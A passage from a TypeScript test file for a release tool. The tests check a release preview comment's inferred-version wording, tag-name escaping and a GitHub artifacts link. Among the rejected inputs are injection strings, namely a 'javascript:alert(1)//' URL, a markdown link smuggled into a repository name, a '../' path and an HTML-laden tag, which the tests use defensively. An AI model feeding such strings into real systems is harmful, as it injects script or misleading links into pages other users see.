    commits: 12,
    breaking: 0,
    features: 2,
    fixes: 3,
  } as const;

  it("says the version was worked out and from what", () => {
    const body = renderPreviewComment(bundle, { ...options, inferred });
    expect(body).toContain(
      "## Release preview: Pebble 1.2.0\n\nVersion worked out from 12 commits since v1.2.0 (2 features, 3 fixes, 0 breaking changes): a minor release. Pass `--version` to name it.",
    );
    expect(renderPreviewComment(bundle, options)).not.toContain("Version worked out");
  });

  it("names the first-release setting when there was no tag", () => {
    const body = renderPreviewComment(bundle, {
      ...options,
      inferred: { ...inferred, version: "1.0.0", from: null, bump: "first", commits: 1 },
    });
    expect(body).toContain(
      "Version worked out from 1 commit: no release tag yet, so this is the first release (`release.infer_version.first`).",
    );
  });

  it("escapes the tag name", () => {
    const body = renderPreviewComment(bundle, {
      ...options,
      inferred: { ...inferred, from: "web@<b>|`1`" },
    });
    expect(body).toContain("since web@&lt;b&gt;\\|'1' (");
  });
});

describe("the launch kit line in the preview comment", () => {
  const options = { kept: [], branch: "justshipped/1.2.0", repo: "example/pebble" };
  const RUN = "https://github.com/example/pebble/actions/runs/123456789#artifacts";
  const env =
    (values: Record<string, string>) =>
    (name: string): string | undefined =>
      values[name];
  const github = {
    JUSTSHIPPED_LAUNCH_KIT: "true",
    GITHUB_SERVER_URL: "https://github.com",
    GITHUB_REPOSITORY: "example/pebble",
    GITHUB_RUN_ID: "123456789",
  };

  it("links the run's artifacts from GitHub's own run values when the kit is built", () => {
    expect(launchKitLink(env(github))).toBe(RUN);
    expect(launchKitLink(env({ ...github, GITHUB_SERVER_URL: "https://ghe.example.com/" }))).toBe(
      "https://ghe.example.com/example/pebble/actions/runs/123456789#artifacts",
    );
    const body = renderPreviewComment(bundle, { ...options, kitLink: RUN });
    expect(body.trimEnd().split("\n").at(-1)).toBe(
      `Look it over without running anything: the launch kit page is in [this run's artifacts](${RUN}). It is for the team: the drafts are not public before the release ships.`,
    );
  });

  it("has no line when the kit is off or a run value is not the shape GitHub gives", () => {
    expect(launchKitLink(env({ ...github, JUSTSHIPPED_LAUNCH_KIT: "false" }))).toBeUndefined();
    expect(launchKitLink(env({ ...github, JUSTSHIPPED_LAUNCH_KIT: "" }))).toBeUndefined();
    for (const bad of [
      { GITHUB_SERVER_URL: "http://github.com" },
      { GITHUB_SERVER_URL: "javascript:alert(1)//" },
      { GITHUB_REPOSITORY: "example/pebble) [x](https://pebble.example.com" },
      { GITHUB_REPOSITORY: "../pebble" },
      { GITHUB_REPOSITORY: "example" },
      { GITHUB_RUN_ID: "12a" },
      { GITHUB_RUN_ID: "" },
    ]) {
      expect(launchKitLink(env({ ...github, ...bad }))).toBeUndefined();
    }
    const { GITHUB_RUN_ID: _, ...noRun } = github;
    expect(launchKitLink(env(noRun))).toBeUndefined();
    for (const kitLink of [
      undefined,
      "https://pebble.example.com/kit",
      "http://github.com/a/b/actions/runs/1#artifacts",
    ]) {
      expect(renderPreviewComment(bundle, { ...options, kitLink })).not.toContain("launch kit");
    }
  });
});
